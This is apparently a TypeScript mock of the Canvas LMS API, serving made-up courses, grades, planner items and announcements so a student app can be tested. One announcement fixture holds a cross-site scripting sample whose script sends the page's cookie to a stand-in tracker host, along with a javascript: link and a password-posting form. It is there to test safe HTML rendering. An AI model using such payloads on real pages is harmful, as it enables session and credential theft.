// A fake Canvas API with made-up courses, for testing without a real account.
// It mimics the quirks the app has to handle: pagination, rate limiting, hidden grades,
// courses you can't open yet, and items that should be filtered out. The courses'
// assignments, scores and grade totals are in mock-grades.json.

import { createServer, type IncomingMessage, type Server, type ServerResponse } from 'node:http'
import type { AddressInfo } from 'node:net'
import mockGrades from './mock-grades.json'

export const MOCK_TOKEN = 'mock-token'

function at(now: Date, dayOffset: number, hour: number, minute = 0): string {
  const d = new Date(now)
  d.setHours(0, 0, 0, 0)
  // Calendar days, so an item stays on its day when the clocks change in between.
  d.setDate(d.getDate() + dayOffset)
  d.setHours(hour, minute, 0, 0)
  return d.toISOString()
}

const SYLLABUS_TEXT = `<h2>Course Syllabus</h2><p>${'Grading is based on exams, quizzes, labs and participation. '.repeat(8)}</p>`

/** A syllabus written out in Canvas's editor, with the things the app's HTML view has to handle. */
const RICH_SYLLABUS = [
  '<link rel="stylesheet" href="/mobile_theme.css"><script src="/mobile_theme.js"></script>',
  '<h2>BIO 201: Cell Biology</h2>',
  '<p><strong>Instructor:</strong> Prof. Elena Rivera &middot; <a href="mailto:rivera@school.example.edu">rivera@school.example.edu</a><br>',
  '<strong>Office hours:</strong> Tuesdays and Thursdays, 2&ndash;4pm, Science Hall 214</p>',
  '<h3>Grading</h3>',
  '<table border="1"><thead><tr><th>Category</th><th>Weight</th><th>Notes</th></tr></thead><tbody>',
  '<tr><td>Exams</td><td>45%</td><td>Two midterms and a cumulative final</td></tr>',
  '<tr><td>Quizzes</td><td>20%</td><td>Your lowest quiz score is dropped</td></tr>',
  '<tr><td>Labs</td><td>25%</td><td>Reports are due a week after each lab</td></tr>',
  '<tr><td>Participation</td><td>10%</td><td>&nbsp;</td></tr></tbody></table>',
  '<h3>Policies</h3>',
  '<ul><li>Late labs lose 10% a day, up to 3 days.</li><li>Missed exams need a note from the Dean of Students.</li>',
  '<li>Academic integrity: read the <a href="https://www.example.edu/integrity" target="_blank">university policy<span class="screenreader-only">Links to an external site.</span></a>.</li></ul>',
  '<p>Growth rates in lab 6 use <img class="equation_image" src="/equation_images/N(t)%3DN_0e%5E%7Brt%7D" alt="LaTeX: N(t)=N_0e^{rt}" data-equation-content="N(t)=N_0e^{rt}">.</p>',
  '<blockquote><p>Bring a lab notebook to every lab. No food or drink at the benches.</p></blockquote>'
].join('')

/** An announcement with a script, a tracking image and an off-site link, for checking it shows safely (#36). */
const UNSAFE_MESSAGE = [
  '<p onclick="steal()">Welcome to <strong>BIO 201</strong>! Start with the reading below.</p>',
  "<script>fetch('https://tracker.example/steal?c=' + document.cookie)</script><style>p { color: red }</style>",
  '<img src="https://tracker.example/pixel.gif?u=42" width="1" height="1" alt="">',
  '<p>Read <a href="https://www.example.org/cell-biology-primer" target="_blank">this primer<span class="screenreader-only">Links to an external site.</span></a>',
  ' and <a href="javascript:alert(document.cookie)">don&rsquo;t click this</a>.</p>',
  '<form action="https://tracker.example/form"><input name="password" value="secret"><button>Send</button></form>'
].join('')

/** A course's assignment groups, grade settings and totals, from mock-grades.json. */
function gradeData(id: number) {
  return mockGrades.courses.find((c) => c.id === id)
}

/** The grade settings and the totals Canvas shows the student, for a course's own fields. */
function gradeFields(id: number) {
  const course = gradeData(id)!
  return {
    apply_assignment_group_weights: course.apply_assignment_group_weights,
    grading_standard_id: course.grading_standard_id,
    enrollments: [{ type: 'student', ...course.enrollment }]
  }
}

type MockSubmission = { score: number | null; excused: boolean; workflow_state: string; grade?: string }
type MockAssignment = {
  id: number
  name: string
  points_possible: number
  submission_types: string[]
  omit_from_final_grade: boolean
  published: boolean
  grading_type?: string
  submission?: MockSubmission
}
type MockGroup = { id: number; name: string; assignments: MockAssignment[] } & Record<string, unknown>

/** A course's assignment groups from mock-grades.json. */
function groupsOf(id: number): MockGroup[] {
  return (gradeData(id)?.assignment_groups ?? []) as MockGroup[]
}

/** Due dates for work still to do that isn't in the planner or the Missing list: [days from today, hour, minute]. */
const DUE_LATER: Record<number, [number, number, number?]> = { 6103: [11, 13], 6203: [16, 9], 6304: [3, 17], 6402: [9, 10, 30] }
/** Handed in late, with this many points taken off. */
const LATE: Record<number, number> = { 6113: 2, 6217: 1 }
/** Graded 0 because nothing was handed in. */
const MISSED = new Set([6213])
/** Courses whose instructor hides the class statistics. */
const NO_STATISTICS = new Set([103])

const rating = (id: string, description: string, points: number) => ({ id, description, long_description: '', points })

type MockCriterion = {
  id: string
  description: string
  long_description?: string
  points: number
  ratings: ReturnType<typeof rating>[]
}

/** Rubrics, and the student's marks once the grade is posted. Row ids are the keys in the marks. */
const RUBRICS: Record<number, { title: string; criteria: MockCriterion[]; marks?: Record<string, unknown> }> = {
  9009: {
    title: 'Lab report rubric',
    criteria: [
      {
        id: '_h',
        description: 'Hypothesis',
        long_description: 'States a testable hypothesis about enzyme activity.',
        points: 10,
        ratings: [rating('h1', 'Clear and testable', 10), rating('h2', 'Vague', 5), rating('h3', 'Missing', 0)]
      },
      {
        id: '_d',
        description: 'Data and graphs',
        long_description: 'Labeled axes, units and a fitted curve.',
        points: 20,
        ratings: [rating('d1', 'Complete', 20), rating('d2', 'Some gaps', 12), rating('d3', 'Missing', 0)]
      },
      {
        id: '_c',
        description: 'Discussion',
        points: 10,
        ratings: [rating('c1', 'Insightful', 10), rating('c2', 'Adequate', 6), rating('c3', 'Missing', 0)]
      }
    ]
  },
  6301: {
    title: 'Argument essay rubric',
    criteria: [
      {
        id: '8226_6432',
        description: 'Thesis',
        long_description: 'A clear, arguable claim.',
        points: 40,
        ratings: [rating('t1', 'Excellent', 40), rating('t2', 'Good', 32), rating('t3', 'Developing', 20)]
      },
      {
        id: '8226_6433',
        description: 'Evidence',
        points: 40,
        ratings: [rating('e1', 'Excellent', 40), rating('e2', 'Good', 32), rating('e3', 'Developing', 20)]
      },
      {
        id: '8226_6434',
        description: 'Style and mechanics',
        points: 20,
        ratings: [rating('s1', 'Polished', 20), rating('s2', 'Some errors', 15), rating('s3', 'Many errors', 8)]
      }
    ],
    // 95 in all, the essay's score.
    marks: {
      '8226_6432': { points: 40, rating_id: 't1', comments: 'Sharp, arguable thesis.' },
      '8226_6433': { points: 37, rating_id: null, comments: 'Strong sources. One claim in section 3 needs a citation.' },
      '8226_6434': { points: 18, rating_id: null, comments: '' }
    }
  }
}

/** Comments on the student's submission. */
const COMMENTS: Record<number, { id: number; author_name: string; comment: string; daysAgo: number }[]> = {
  6301: [{ id: 1, author_name: 'Lin Chen', comment: 'Strong argument. Watch the transitions between sections 2 and 3.', daysAgo: 30 }],
  6122: [{ id: 2, author_name: 'Elena Rivera', comment: 'Good data. Label the axes on your second graph next time.', daysAgo: 40 }]
}

const DESCRIPTIONS: Record<number, string> = {
  9009:
    '<h3>Enzyme kinetics</h3><p>Write up your results from Lab 8. Your report should include:</p>' +
    '<ul><li>Your hypothesis</li><li>A graph of reaction rate against substrate concentration</li>' +
    '<li>A discussion of K<sub>m</sub> and V<sub>max</sub></li></ul>' +
    '<p>Upload one PDF. Use the <a href="/courses/101/files/12">report template</a>.</p>',
  6301:
    '<p>Write a 1,500-word argument about a local issue you care about. Use at least four sources.</p>' +
    '<p><strong>Bring a printed copy to class.</strong></p>'
}

const roundTo1 = (n: number) => Math.round(n * 10) / 10

/**
 * Turns a course's mock assignments into what Canvas sends: due dates relative to today
 * (matching the planner and the Missing list), the link, and how the submission went. A graded
 * submission without a score is a grade the instructor hasn't posted, so Canvas leaves out the
 * score and grade.
 */
function assignmentPresenter(courseId: number, data: Fixtures, now: Date, origin: string, includes: string[]) {
  const all = groupsOf(courseId).flatMap((g) => g.assignments)
  const handedIn = all
    .filter((a) => a.submission && a.submission.workflow_state !== 'unsubmitted')
    .map((a) => a.id)
    .sort((x, y) => x - y)
  const day = 86_400_000

  return (assignment: MockAssignment, groupId: number) => {
    const { submission, ...fields } = assignment
    const planned = data.planner.find((p) => p.course_id === courseId && p.plannable_id === assignment.id)
    const missing = data.missing.find((m) => m.course_id === courseId && m.id === assignment.id)
    const later = DUE_LATER[assignment.id]
    const index = handedIn.indexOf(assignment.id)
    const dueAt = assignment.submission_types.includes('not_graded')
      ? null
      : planned
        ? ((planned.plannable as { due_at?: string }).due_at ?? null)
        : missing
          ? missing.due_at
          : later
            ? at(now, later[0], later[1], later[2] ?? 0)
            : index >= 0
              ? at(now, -3 - 5 * (handedIn.length - 1 - index), 23, 59)
              : null
    const due = dueAt ? Date.parse(dueAt) : now.getTime() - day
    const lateBy = LATE[assignment.id]
    const hidden = submission?.workflow_state === 'graded' && submission.score === null && !submission.excused
    const posted = submission?.workflow_state === 'graded' && !hidden
    const turnedIn =
      !!submission && submission.workflow_state !== 'unsubmitted' && !submission.excused && !MISSED.has(assignment.id)
    const points = assignment.points_possible

    return {
      ...fields,
      assignment_group_id: groupId,
      due_at: dueAt,
      html_url: `${origin}/courses/${courseId}/assignments/${assignment.id}`,
      grading_type: assignment.grading_type ?? 'points',
      ...(includes.includes('submission') &&
        submission && {
          submission: {
            ...(hidden
              ? { excused: false, workflow_state: 'graded' }
              : { ...submission, grade: submission.grade ?? (submission.score === null ? null : String(submission.score)) }),
            submitted_at: turnedIn ? new Date(due + (lateBy ? day : -day)).toISOString() : null,
            posted_at: posted ? new Date(due + 2 * day).toISOString() : null,
            late: Boolean(lateBy),
            points_deducted: lateBy ?? null,
            missing: MISSED.has(assignment.id) || Boolean(missing),
            attempt: turnedIn ? 1 : null
          }
        }),
      ...(includes.includes('score_statistics') &&
        posted &&
        submission?.score != null &&
        !submission.excused &&
        points > 0 &&
        !NO_STATISTICS.has(courseId) && {
          score_statistics: {
            min: roundTo1(points * 0.42),
            max: points,
            mean: roundTo1(points * 0.78),
            ...(courseId === 101 && {
              lower_q: roundTo1(points * 0.68),
              median: roundTo1(points * 0.8),
              upper_q: roundTo1(points * 0.9)
            })
          }
        })
    }
  }
}

type Fixtures = ReturnType<typeof fixtures>

/** Courses starred in Canvas when the mock runs with `starred: true`. */
const STARRED = new Set([101, 102, 103, 104])

function fixtures(now: Date) {
  const fall = { name: 'Fall 2026', end_at: at(now, 20, 0) }
  const courses = [
    {
      id: 101,
      name: 'BIO 201: Cell Biology',
      course_code: 'BIO 201',
      syllabus_body: RICH_SYLLABUS,
      term: fall,
      ...gradeFields(101)
    },
    {
      id: 102,
      name: 'CHEM 110: General Chemistry',
      course_code: 'CHEM 110',
      syllabus_body: '<p>See the <a href="/courses/102/files/555/download">syllabus PDF</a>.</p>',
      term: fall,
      ...gradeFields(102)
    },
    {
      id: 103,
      name: 'ENGL 102: Writing & Argument',
      course_code: 'ENGL 102',
      syllabus_body: null,
      term: fall,
      ...gradeFields(103)
    },
    {
      id: 104,
      name: 'MATH 241: Calculus III',
      course_code: 'MATH 241',
      hide_final_grades: true,
      syllabus_body: SYLLABUS_TEXT,
      term: fall,
      ...gradeFields(104)
    },
    {
      id: 105,
      name: 'UNIV 100: First-Year Seminar',
      course_code: 'UNIV 100',
      syllabus_body: '<p>Pass/fail seminar.</p>',
      term: fall,
      ...gradeFields(105)
    },
    { id: 106, access_restricted_by_date: true },
    {
      // Last year's course that Canvas still lists as active.
      id: 107,
      name: 'PSYC 101: Intro to Psychology',
      course_code: 'PSYC 101',
      syllabus_body: null,
      term: { name: 'Spring 2025', end_at: at(now, -200, 0) },
      ...gradeFields(107)
    }
  ]

  const sub = (s: Record<string, boolean>) => ({
    submitted: false,
    graded: false,
    late: false,
    missing: false,
    excused: false,
    ...s
  })

  const planner = [
    {
      plannable_id: 9001,
      plannable_type: 'assignment',
      course_id: 103,
      html_url: '/courses/103/assignments/9001',
      plannable: { title: 'Reading Response 12', due_at: at(now, 0, 9), points_possible: 10 },
      submissions: sub({ submitted: true, graded: true })
    },
    {
      plannable_id: 9002,
      plannable_type: 'quiz',
      course_id: 101,
      html_url: '/courses/101/quizzes/9002',
      plannable: { title: 'Quiz 9: Membrane Transport', due_at: at(now, 0, 23, 59), points_possible: 20 },
      submissions: sub({})
    },
    {
      plannable_id: 9003,
      plannable_type: 'assignment',
      course_id: 102,
      html_url: '/courses/102/assignments/9003',
      plannable: { title: 'Problem Set 11', due_at: at(now, 1, 23, 59), points_possible: 25 },
      submissions: sub({ submitted: true })
    },
    {
      plannable_id: 9004,
      plannable_type: 'planner_note',
      course_id: null,
      context_name: undefined,
      plannable: { title: 'Email TA about the lab 6 regrade', todo_date: at(now, 1, 12) },
      submissions: false
    },
    {
      plannable_id: 9005,
      plannable_type: 'assignment',
      course_id: 104,
      html_url: '/courses/104/assignments/9005',
      plannable: { title: 'WebAssign 14.6', due_at: at(now, 2, 23, 59), points_possible: 12 },
      submissions: sub({})
    },
    {
      plannable_id: 9006,
      plannable_type: 'assessment_request',
      course_id: 103,
      html_url: '/courses/103/assignments/9010/submissions/77',
      plannable: { title: 'Peer review: Final Portfolio draft', todo_date: at(now, 2, 17) },
      submissions: false
    },
    {
      plannable_id: 9007,
      plannable_type: 'assignment',
      course_id: 103,
      html_url: '/courses/103/assignments/9007',
      plannable: { title: 'Final Portfolio', due_at: at(now, 3, 17), points_possible: 150 },
      submissions: sub({})
    },
    {
      plannable_id: 9008,
      plannable_type: 'discussion_topic',
      course_id: 102,
      html_url: '/courses/102/discussion_topics/9008',
      plannable: { title: 'Final exam review: post one question', due_at: at(now, 4, 23, 59), points_possible: 5 },
      submissions: sub({})
    },
    {
      plannable_id: 9009,
      plannable_type: 'assignment',
      course_id: 101,
      html_url: '/courses/101/assignments/9009',
      plannable: { title: 'Lab Report 8: Enzyme Kinetics', due_at: at(now, 5, 23, 59), points_possible: 40 },
      submissions: sub({})
    },
    {
      plannable_id: 9010,
      plannable_type: 'calendar_event',
      course_id: 105,
      html_url: '/calendar?event_id=9010',
      plannable: { title: 'Advising appointment', start_at: at(now, 6, 14) },
      submissions: false
    },
    {
      plannable_id: 9011,
      plannable_type: 'assignment',
      course_id: 104,
      html_url: '/courses/104/assignments/9011',
      plannable: { title: 'Final Exam', due_at: at(now, 9, 10, 30), points_possible: 200 },
      submissions: sub({})
    },
    {
      plannable_id: 9012,
      plannable_type: 'quiz',
      course_id: 101,
      html_url: '/courses/101/quizzes/9012',
      plannable: { title: 'Final Exam', due_at: at(now, 11, 13), points_possible: 150 },
      submissions: sub({})
    },
    // Should be filtered out: announcement, a course that isn't in the list, and an item past the window.
    {
      plannable_id: 9013,
      plannable_type: 'announcement',
      course_id: 101,
      plannable: { title: 'Announcement in the planner' }
    },
    {
      plannable_id: 9014,
      plannable_type: 'assignment',
      course_id: 999,
      plannable: { title: 'Old course assignment', due_at: at(now, 2, 12) },
      submissions: sub({})
    },
    {
      plannable_id: 9015,
      plannable_type: 'assignment',
      course_id: 102,
      plannable: { title: 'Way in the future', due_at: at(now, 30, 12) },
      submissions: sub({})
    }
  ].map((item) => ({ ...item, plannable_date: item.plannable.due_at ?? item.plannable.todo_date ?? item.plannable.start_at }))

  const missing = [
    // No due date (the instructor marked it missing by hand). Listed first so the sort has to move it.
    { id: 7005, name: 'Reading journal', course_id: 103, due_at: null, points_possible: 15, html_url: '' },
    { id: 7001, name: 'Lab 9 Pre-lab', course_id: 102, due_at: at(now, -3, 8), points_possible: 10, html_url: '' },
    { id: 7002, name: 'Quiz 7: Cell Signaling', course_id: 101, due_at: at(now, -10, 23, 59), points_possible: 20, html_url: '' },
    {
      id: 7003,
      name: 'WebAssign 14.3',
      course_id: 104,
      due_at: at(now, -6, 23, 59),
      points_possible: 12,
      html_url: '',
      planner_override: { marked_complete: true }
    },
    { id: 7004, name: 'Old course essay', course_id: 999, due_at: at(now, -40, 12), points_possible: 50, html_url: '' }
  ]

  const announcements = [
    {
      id: 8001,
      title: 'Final exam review session Thursday',
      context_code: 'course_101',
      posted_at: at(now, -1, 15, 20),
      user_name: 'Prof. Rivera',
      message:
        '<p>We&rsquo;ll meet in Room 214 from 6&ndash;8pm. Bring questions on chapters 9&ndash;12; I&#39;ll go through last year&apos;s exam.</p>'
    },
    {
      id: 8002,
      title: 'Lab 10 is cancelled',
      context_code: 'course_102',
      posted_at: at(now, -3, 9, 5),
      author: { display_name: 'Dr. Okafor' },
      message: '<p>Lab 10 will not meet this week. Your lab grade will be averaged over the remaining labs.</p>'
    },
    {
      id: 8003,
      title: 'Portfolio rubric posted',
      context_code: 'course_103',
      posted_at: at(now, -5, 11),
      user_name: 'Ms. Chen',
      message: '<p>The rubric for the Final Portfolio is now under Files &gt; Rubrics.</p>'
    },
    {
      id: 8004,
      title: 'Office hours moved',
      context_code: 'course_104',
      posted_at: at(now, -20, 10),
      user_name: 'Prof. Haddad',
      message: '<p>Too old to show.</p>'
    },
    // Older than the dashboard's two weeks, so they only show on the course's Announcements page.
    {
      id: 8005,
      title: 'Lab 6 plan and the week ahead',
      context_code: 'course_101',
      posted_at: at(now, -16, 8, 45),
      user_name: 'Prof. Rivera',
      message: [
        '<h3>This week</h3><ol><li>Read chapter 8 before Tuesday.</li><li>Lab 6 is on Thursday:<ul><li>Bring goggles</li><li>Print the worksheet</li></ul></li></ol>',
        '<p>Here&rsquo;s the setup for the bench:</p><p><img src="/courses/101/files/701/preview?verifier=mock" alt="Lab 6 bench setup"></p>',
        '<p>Watch this before lab:</p><iframe src="https://www.youtube.com/embed/mock123" title="Pipetting basics" width="560" height="315"></iframe>',
        '<p>Use this to log your readings:</p><pre>time (min)  absorbance\n0           0.00\n5           0.12</pre>'
      ].join(''),
      attachments: [{ id: 702, display_name: 'Lab 6 worksheet.pdf', url: '/files/702/download?verifier=mock', size: 184320 }]
    },
    {
      id: 8006,
      title: 'Welcome to BIO 201',
      context_code: 'course_101',
      posted_at: at(now, -30, 9),
      user_name: 'Prof. Rivera',
      message: UNSAFE_MESSAGE
    }
  ]

  // Each course's navigation, and who teaches it. Instructors hide tabs, rename them and add links.
  const tab = (courseId: number, id: string, label: string, position: number, more: Record<string, unknown> = {}) => ({
    id,
    label,
    html_url: id === 'home' ? `/courses/${courseId}` : `/courses/${courseId}/${id}`,
    position,
    visibility: 'public',
    type: 'internal',
    ...more
  })
  const tabs: Record<number, unknown[]> = {
    101: [
      tab(101, 'home', 'Home', 1),
      tab(101, 'announcements', 'Announcements', 2),
      tab(101, 'syllabus', 'Syllabus', 3),
      tab(101, 'modules', 'Weekly Plan', 4),
      tab(101, 'assignments', 'Assignments', 5),
      tab(101, 'quizzes', 'Quizzes', 6),
      tab(101, 'grades', 'Grades', 7),
      tab(101, 'people', 'People', 8),
      tab(101, 'files', 'Files', 9, { hidden: true }),
      tab(101, 'context_external_tool_4', 'Lecture Recordings', 10, {
        type: 'external',
        html_url: '/courses/101/external_tools/4'
      })
    ],
    102: [
      tab(102, 'home', 'Home', 1),
      tab(102, 'assignments', 'Assignments', 2),
      tab(102, 'discussions', 'Discussions', 3, { html_url: '/courses/102/discussion_topics' }),
      tab(102, 'grades', 'Grades', 4),
      tab(102, 'pages', 'Pages', 5, { html_url: '/courses/102/wiki' }),
      tab(102, 'files', 'Files', 6)
    ],
    103: [tab(103, 'home', 'Home', 1), tab(103, 'assignments', 'Assignments', 2), tab(103, 'grades', 'Grades', 3)],
    104: [tab(104, 'home', 'Home', 1), tab(104, 'syllabus', 'Syllabus', 2), tab(104, 'assignments', 'Assignments', 3)],
    107: [tab(107, 'home', 'Home', 1), tab(107, 'grades', 'Grades', 2)]
    // Not 105: Canvas answers 404 for its tabs.
  }

  const person = (id: number, name: string, type: string) => ({ id, name, enrollments: [{ type }] })
  const teachers: Record<number, unknown[]> = {
    101: [
      person(23, 'Priya Nair', 'TaEnrollment'),
      person(21, 'Elena Rivera', 'TeacherEnrollment'),
      person(22, 'Marcus Bell', 'TaEnrollment')
    ],
    102: [person(24, 'Chidi Okafor', 'TeacherEnrollment')],
    103: [person(25, 'Lin Chen', 'TeacherEnrollment')],
    105: [person(26, 'Dana Whitfield', 'TeacherEnrollment')],
    107: [person(27, 'Robin Castellanos', 'TeacherEnrollment')]
    // Not 104: Canvas won't let students see who's in it.
  }

  const colors = {
    custom_colors: { course_101: '#2E7D32', course_102: '#C2410C', course_103: '#7E3FBF', course_104: '#1D5FC4' }
  }

  return { courses, planner, missing, announcements, tabs, teachers, colors }
}

function send(res: ServerResponse, status: number, body: unknown, headers: Record<string, string> = {}) {
  res.writeHead(status, { 'Content-Type': 'application/json', ...headers })
  res.end(JSON.stringify(body))
}

/** Serves a list in pages of `pageSize`, with a Canvas-style Link header. */
function paginate(req: IncomingMessage, res: ServerResponse, origin: string, items: unknown[], pageSize: number) {
  const url = new URL(req.url ?? '/', origin)
  const page = Number(url.searchParams.get('page') ?? '1')
  const slice = items.slice((page - 1) * pageSize, page * pageSize)
  const links: string[] = []
  if (page * pageSize < items.length) {
    const next = new URL(url)
    next.searchParams.set('page', String(page + 1))
    links.push(`<${next}>; rel="next"`)
  }
  send(res, 200, slice, links.length ? { Link: links.join(',') } : {})
}

export interface MockOptions {
  /** Whether some courses are starred in Canvas (default true). */
  starred?: boolean
}

export function startMockCanvas(
  port = 4010,
  { starred = true }: MockOptions = {}
): Promise<{ server: Server; baseUrl: string; requests: string[] }> {
  const requests: string[] = []
  let rateLimitedOnce = false

  const server = createServer((req, res) => {
    const origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
    const url = new URL(req.url ?? '/', origin)
    requests.push(`${req.method} ${url.pathname}${url.search}`)

    if (req.headers.authorization !== `Bearer ${MOCK_TOKEN}`) {
      // Canvas sends this header only for a bad token, not for pages you aren't allowed to see.
      return send(res, 401, { errors: [{ message: 'Invalid access token.' }] }, { 'WWW-Authenticate': 'Bearer realm="canvas-lms"' })
    }

    const now = new Date()
    const data = fixtures(now)
    const path = url.pathname

    // Like Canvas, these fields only come back when the request asks for them.
    const presentCourse = (c: (typeof data.courses)[number], includes: string[]) => {
      const grades = gradeData(c.id)
      return {
        ...c,
        ...(includes.includes('favorites') && { is_favorite: starred && STARRED.has(c.id) }),
        ...(includes.includes('grading_scheme') &&
          grades && {
            // Canvas sends its default scheme for courses that don't use one.
            grading_scheme:
              mockGrades.grading_schemes[(grades.grading_scheme ?? 'canvas_default') as keyof typeof mockGrades.grading_schemes],
            points_based_grading_scheme: false
          }),
        ...(includes.includes('current_grading_period_scores') &&
          grades && { has_grading_periods: false, has_weighted_grading_periods: false })
      }
    }

    if (path === '/api/v1/users/self') return send(res, 200, { id: 1, name: 'Sample Student', short_name: 'Sam' })
    if (path === '/api/v1/users/self/colors') return send(res, 200, data.colors)
    // Pages of 2 regardless of per_page, so pagination always gets exercised.
    if (path === '/api/v1/courses') {
      const includes = url.searchParams.getAll('include[]')
      return paginate(req, res, origin, data.courses.map((c) => presentCourse(c, includes)), 2)
    }

    const courseMatch = path.match(/^\/api\/v1\/courses\/(\d+)$/)
    if (courseMatch) {
      const course = data.courses.find((c) => c.id === Number(courseMatch[1]))
      if (!course || 'access_restricted_by_date' in course) return send(res, 404, { errors: [{ message: 'not found' }] })
      return send(res, 200, presentCourse(course, url.searchParams.getAll('include[]')))
    }

    const groupMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/assignment_groups$/)
    if (groupMatch) {
      const id = Number(groupMatch[1])
      if (id === 102 && !rateLimitedOnce) {
        rateLimitedOnce = true
        res.writeHead(403, { 'Content-Type': 'text/plain' })
        return res.end('403 Forbidden (Rate Limit Exceeded)')
      }
      if (!gradeData(id)) return send(res, 404, { errors: [{ message: 'not found' }] })
      // Assignments, and the student's submission for each, only when the request asks for them.
      const includes = url.searchParams.getAll('include[]')
      const present = assignmentPresenter(id, data, now, origin, includes)
      const groups = groupsOf(id).map(({ assignments, ...group }) =>
        includes.includes('assignments') ? { ...group, assignments: assignments.map((a) => present(a, group.id)) } : group
      )
      return send(res, 200, groups)
    }

    // One assignment, with its instructions and rubric, or the student's own submission for it.
    const assignmentMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/assignments\/(\d+)(\/submissions\/self)?$/)
    if (assignmentMatch) {
      const courseId = Number(assignmentMatch[1])
      const id = Number(assignmentMatch[2])
      const group = groupsOf(courseId).find((g) => g.assignments.some((a) => a.id === id))
      const assignment = group?.assignments.find((a) => a.id === id)
      if (!group || !assignment) return send(res, 404, { errors: [{ message: 'The specified resource does not exist.' }] })
      const includes = url.searchParams.getAll('include[]')
      const rubric = RUBRICS[id]

      if (assignmentMatch[3]) {
        const { submission } = assignmentPresenter(courseId, data, now, origin, ['submission'])(assignment, group.id)
        if (!submission) return send(res, 404, { errors: [{ message: 'The specified resource does not exist.' }] })
        return send(res, 200, {
          id: id * 10,
          assignment_id: id,
          ...submission,
          ...(includes.includes('rubric_assessment') && submission.posted_at && rubric?.marks && { rubric_assessment: rubric.marks }),
          ...(includes.includes('submission_comments') && {
            submission_comments: (COMMENTS[id] ?? []).map(({ daysAgo, ...comment }) => ({ ...comment, created_at: at(now, -daysAgo, 14) }))
          })
        })
      }

      return send(res, 200, {
        ...assignmentPresenter(courseId, data, now, origin, includes)(assignment, group.id),
        description: DESCRIPTIONS[id] ?? `<p>Instructions for ${assignment.name}. Ask in the course discussion if anything's unclear.</p>`,
        ...(rubric && {
          rubric: rubric.criteria,
          rubric_settings: {
            title: rubric.title,
            points_possible: rubric.criteria.reduce((sum, row) => sum + row.points, 0),
            hide_score_total: false,
            hide_points: false
          }
        })
      })
    }

    const tabsMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/tabs$/)
    if (tabsMatch) {
      const tabs = data.tabs[Number(tabsMatch[1])]
      return tabs ? paginate(req, res, origin, tabs, 4) : send(res, 404, { errors: [{ message: 'not found' }] })
    }

    const usersMatch = path.match(/^\/api\/v1\/courses\/(\d+)\/users$/)
    if (usersMatch) {
      const teachers = data.teachers[Number(usersMatch[1])]
      return teachers
        ? paginate(req, res, origin, teachers, 2)
        : send(res, 403, { status: 'unauthorized', errors: [{ message: 'user not authorized to perform that action' }] })
    }

    if (path === '/api/v1/planner/items') {
      const start = Date.parse(url.searchParams.get('start_date') ?? '')
      const end = Date.parse(url.searchParams.get('end_date') ?? '')
      const items = data.planner.filter((i) => {
        const t = Date.parse(i.plannable_date ?? '')
        return (!Number.isFinite(start) || t >= start) && (!Number.isFinite(end) || t <= end)
      })
      return paginate(req, res, origin, items, 100)
    }

    if (path === '/api/v1/users/self/missing_submissions') {
      const items = data.missing.map((m) => ({ ...m, html_url: `${origin}/courses/${m.course_id}/assignments/${m.id}` }))
      return send(res, 200, items)
    }

    if (path === '/api/v1/announcements') {
      const codes = url.searchParams.getAll('context_codes[]')
      const start = Date.parse(url.searchParams.get('start_date') ?? '')
      const items = data.announcements
        .filter((a) => codes.includes(a.context_code))
        .filter((a) => !Number.isFinite(start) || Date.parse(a.posted_at) >= start)
        .filter((a, _, all) => {
          if (url.searchParams.get('latest_only') !== 'true') return true
          const sameCourse = all.filter((other) => other.context_code === a.context_code)
          return sameCourse.every((other) => other.posted_at <= a.posted_at)
        })
        .map((a) => ({
          ...a,
          html_url: `${origin}/courses/${a.context_code.slice(7)}/discussion_topics/${a.id}`,
          read_state: a.id === 8001 ? 'unread' : 'read'
        }))
      return send(res, 200, items)
    }

    send(res, 404, { errors: [{ message: `No mock for ${path}` }] })
  })

  return new Promise((resolve) => {
    server.listen(port, '127.0.0.1', () => {
      const { port: actual } = server.address() as AddressInfo
      resolve({ server, baseUrl: `http://127.0.0.1:${actual}`, requests })
    })
  })
}
